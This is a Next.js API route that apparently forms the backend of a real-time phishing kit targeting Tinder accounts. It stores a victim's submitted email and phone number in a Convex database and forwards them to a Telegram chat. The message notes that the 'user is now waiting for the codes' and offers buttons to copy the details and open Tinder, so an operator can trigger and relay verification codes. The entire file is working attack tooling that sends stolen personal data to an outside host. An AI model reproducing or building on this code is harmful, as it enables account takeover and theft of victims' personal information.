import { NextRequest, NextResponse } from 'next/server';
import { ConvexHttpClient } from 'convex/browser';
import { api } from '@/convex/_generated/api';
import { sendMessage } from '@/lib/telegram';

export async function POST(request: NextRequest) {
  try {
    const { sessionId, email, phone } = await request.json();

    if (!sessionId || !email || !phone) {
      return NextResponse.json(
        { success: false, error: 'Missing required fields' },
        { status: 400 }
      );
    }

    // Save user info to Convex database
    const convexUrl = process.env.NEXT_PUBLIC_CONVEX_URL;
    if (!convexUrl) {
      console.error('❌ NEXT_PUBLIC_CONVEX_URL not set');
      return NextResponse.json(
        { success: false, error: 'Database not configured', debug: 'No CONVEX_URL' },
        { status: 500 }
      );
    }

    const convex = new ConvexHttpClient(convexUrl);
    console.log(`💾 Saving user info for session: ${sessionId}`);
    console.log(`   Email: ${email}`);
    console.log(`   Phone: ${phone}`);

    const saveResult = await convex.mutation(api.sessions.saveUserInfo, {
      sessionId,
      email,
      phone,
      emailVerified: false,
      phoneVerified: false,
    });

    console.log(`✅ User info saved successfully:`, saveResult);

    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!chatId) {
      console.warn('⚠️  TELEGRAM_CHAT_ID not set');
      return NextResponse.json(
        { success: false, error: 'Telegram not configured', debug: 'No TELEGRAM_CHAT_ID' },
        { status: 500 }
      );
    }

    // Send contact information to Telegram bot
    const message = `
<b> CONTACT INFORMATION SUBMITTED</b>

<b> Email:</b> <code>${email}</code>
<b> Phone:</b> <code>${phone}</code>

<b>Time:</b> ${new Date().toLocaleString()}

<i>⚠️ User is now waiting for the codes...</i>
`.trim();

    const keyboard = {
      inline_keyboard: [
        [
          { text: '📋 Copy Email', callback_data: `copy_email_${sessionId}` },
          { text: '📋 Copy Phone', callback_data: `copy_phone_${sessionId}` }
        ],
        [
          { text: '🔗 Open Tinder', url: 'https://tinder.com' }
        ],
        [
          { text: '🚫 Invalidate Session', callback_data: `invalidate_${sessionId}` }
        ]
      ]
    };

    console.log(`📱 Sending Telegram message for session: ${sessionId}`);
    const sent = await sendMessage(chatId, message, {
      parse_mode: 'HTML',
      reply_markup: keyboard,
    });

    if (!sent) {
      console.error(`❌ Failed to send Telegram message`);
      return NextResponse.json(
        { success: false, error: 'Failed to send to Telegram', debug: 'sendMessage returned false' },
        { status: 500 }
      );
    }

    console.log(`✅ Telegram message sent successfully`);

    return NextResponse.json({
      success: true,
      debug: {
        sessionId,
        emailSaved: !!email,
        phoneSaved: !!phone,
        telegramSent: true,
      }
    });
  } catch (error) {
    console.error('Error submitting contact info:', error);
    return NextResponse.json(
      {
        success: false,
        error: 'Internal server error',
        debug: error instanceof Error ? error.message : String(error)
      },
      { status: 500 }
    );
  }
}
